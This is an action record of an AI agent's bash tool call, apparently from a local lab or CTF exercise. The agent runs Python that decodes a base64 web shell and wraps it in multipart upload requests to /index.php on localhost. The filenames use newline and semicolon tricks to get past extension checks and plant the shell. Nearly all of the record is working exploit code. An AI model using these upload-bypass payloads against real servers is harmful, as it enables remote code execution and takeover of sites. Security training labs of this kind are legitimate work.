# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 \u003c\u003c 'EOF'\nimport base64\nb64=open('/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/shell2_b64.txt').read().strip()\ndata=base64.b64decode(b64)\nbound='BOUNDARY12345'\nfor tag,name in [('nljpg_php','shell.jpg\\n.php'),('nlphp_jpg','shell.php\\n.jpg'),('semijpg','shell.php;.jpg')]:\n    part=(f'--{bound}\\r\\nContent-Disposition: form-data; name=\"userfile\"; filename=\"{name}\"\\r\\nContent-Type: image/jpeg\\r\\n\\r\\n').encode()+data+f'\\r\\n--{bound}--\\r\\n'.encode()\n    open(f'/home/djx/Agent/Graduation project/.yakit-profile/aispace/1485_session_20261204_5ec6d/up_{tag}.txt','wb').write(\n      b'POST /index.php HTTP/1.1\\r\\nHost: 127.0.0.1:32863\\r\\nContent-Type: multipart/form-data; boundary='+bound.encode()+b'\\r\\nContent-Length: '+str(len(part)).encode()+b'\\r\\n\\r\\n'+part)\nprint('ok')\nEOF"},"identifier":"build_nl_packets"}
```

